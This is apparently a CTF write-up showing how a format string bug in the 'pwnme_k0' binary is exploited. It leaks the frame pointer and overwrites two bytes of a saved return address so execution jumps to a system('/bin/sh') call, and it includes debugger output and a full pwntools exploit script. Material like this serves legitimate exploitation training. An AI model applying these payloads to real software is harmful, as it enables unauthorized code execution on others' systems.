---
title: "Hijacking a Return Address with a Format String"
description: ""
pubDatetime: 2026-01-24
tags: ["Format String Vulnerability", "Pwn"]
categories: ["fmtstr"]
---

## How it works
> A format string vulnerability can redirect execution by changing a function’s saved return address.

## Example – Three White Hats, `pwnme_k0`

### Checksec

```bash
# zer0ptr @ DESKTOP-FHEMUHT in ~/CTF-Training/Pwn/fmtstr/hijack_retaddr on git:master x [12:45:55] 
$ checksec pwnme_k0
[*] '/home/zer0ptr/CTF-Training/Pwn/fmtstr/hijack_retaddr/pwnme_k0'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
```

The binary has NX and Full RELRO enabled. Full RELRO prevents us from modifying the GOT.

### Reading the program
The account display function, `sub_400B07`, contains a format string bug.
```c
int __fastcall sub_400B07(int a1, int a2, int a3, int a4, int a5, int a6, char format, int a8, __int64 a9)
{
  write(0, "Welc0me to sangebaimao!\n", 0x1Au);
  printf(&format);
  return printf((const char *)&a9 + 4);
}
```

Tracing the output back to the caller, we find that the password is read into the same location, at `(char *)&a4 + 4`.
```c
    v6 = read(0, (char *)&a4 + 4, 0x14uLL);
```
The username and password buffers begin 20 bytes apart.

```c
  puts("Input your username(max lenth:20): ");
  fflush(stdout);
  v8 = read(0, &bufa, 0x14uLL);
  if ( v8 && v8 <= 0x14u )
  {
    puts("Input your password(max lenth:20): ");
    fflush(stdout);
    v6 = read(0, (char *)&a4 + 4, 0x14uLL);
    fflush(stdout);
    *(_QWORD *)buf = bufa;
    *(_QWORD *)(buf + 8) = a3;
    *(_QWORD *)(buf + 16) = a4;
```

### Approach

The goal of this challenge is to get a shell. At `0x00000000004008AA`, the binary already has code that calls `system("/bin/sh")`. Returning to that address would run it.

The address of the saved return slot changes between runs, but its offset from `rbp` stays constant. Here’s the plan.
- Find the format argument index.
- Locate the saved frame pointer and return address.
- Use their relative offset to locate the slot holding the return address.
- Write the address of the code that calls `system` into that slot.

### Finding the offset

I used `aaaaaaaa` as the username, entered an arbitrary password, and broke at the `printf` call that prints the password.
```bash
────────────────────────────────────────────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────────────────────────────────────────
00:0000│ rsp 0x7fffffffdc48 —▸ 0x400b2d ◂— lea rax, [rbp + 0x24]
01:0008│ rbp 0x7fffffffdc50 —▸ 0x7fffffffdc90 —▸ 0x7fffffffdd40 ◂— 1
02:0010│+008 0x7fffffffdc58 —▸ 0x400d74 ◂— add rsp, 0x30
03:0018│ rdi 0x7fffffffdc60 ◂— 'aaaaaaaa\n'
04:0020│+018 0x7fffffffdc68 ◂— 0xa /* '\n' */
05:0028│+020 0x7fffffffdc70 ◂— 0x7025702500000000
06:0030│+028 0x7fffffffdc78 ◂— '%p%p%p%p%p%p%p%oM\r@'
07:0038│+030 0x7fffffffdc80 ◂— '%p%p%p%oM\r@'
──────────────────────────────────────────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────────────────────────────────────────
 ► 0   0x7ffff7c606f0 printf
   1         0x400b2d None
   2         0x400d74 None
   3         0x400e98 None
   4   0x7ffff7c29d90 __libc_start_call_main+128
   5   0x7ffff7c29e40 __libc_start_main+128
   6         0x4007d9 None
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> fmtarg 0x7fffffffdc60
The index of format argument : 9 (\"\%8$p\")
```
The offset is `9 - 1 = 8`.


### Changing the return address

Let’s look more closely at the stack at the breakpoint.
The second slot in the frame holds the return address saved by the call to “show account.” Its format argument index is 7.

The first slot holds the caller’s `rbp`. In the run used for this calculation, the difference was `0x00007fffffffdb80 - 0x00007fffffffdb48 = 0x38`. Knowing `rbp` therefore gives us the address of the return slot.

Only the low two bytes differ between `0x0000000000400d74` and `0x00000000004008AA`, so the example changes just the two bytes starting at `0x00007fffffffdb48`.

```asm
.text:00000000004008A6 sub_4008A6      proc near
.text:00000000004008A6 ; __unwind {
.text:00000000004008A6                 push    rbp
.text:00000000004008A7                 mov     rbp, rsp
.text:00000000004008AA <- here         mov     edi, offset command ; "/bin/sh"
.text:00000000004008AF                 call    system
.text:00000000004008B4                 pop     rdi
.text:00000000004008B5                 pop     rsi
.text:00000000004008B6                 pop     rdx
.text:00000000004008B7                 retn
```

### Exploit
```python
from pwn import *
context.log_level="debug"
context.arch="amd64"

sh=process("./pwnme_k0")
binary=ELF("pwnme_k0")
#gdb.attach(sh)

sh.recv()
sh.writeline(b"1"*8)
sh.recv()
sh.writeline(b"%6$p")
sh.recv()
sh.writeline(b"1")
sh.recvuntil(b"0x")
ret_addr = int(sh.recvline().strip(),16) - 0x38
success("ret_addr:"+hex(ret_addr))


sh.recv()
sh.writeline(b"2")
sh.recv()
sh.sendline(p64(ret_addr))
sh.recv()
#sh.writeline("%2214d%8$hn")
#0x4008aa-0x4008a6
sh.writeline(b"%2218d%8$hn")

sh.recv()
sh.writeline(b"1")
sh.recv()
sh.interactive()
```
![images](./images/hijack-retaddr/1.png)
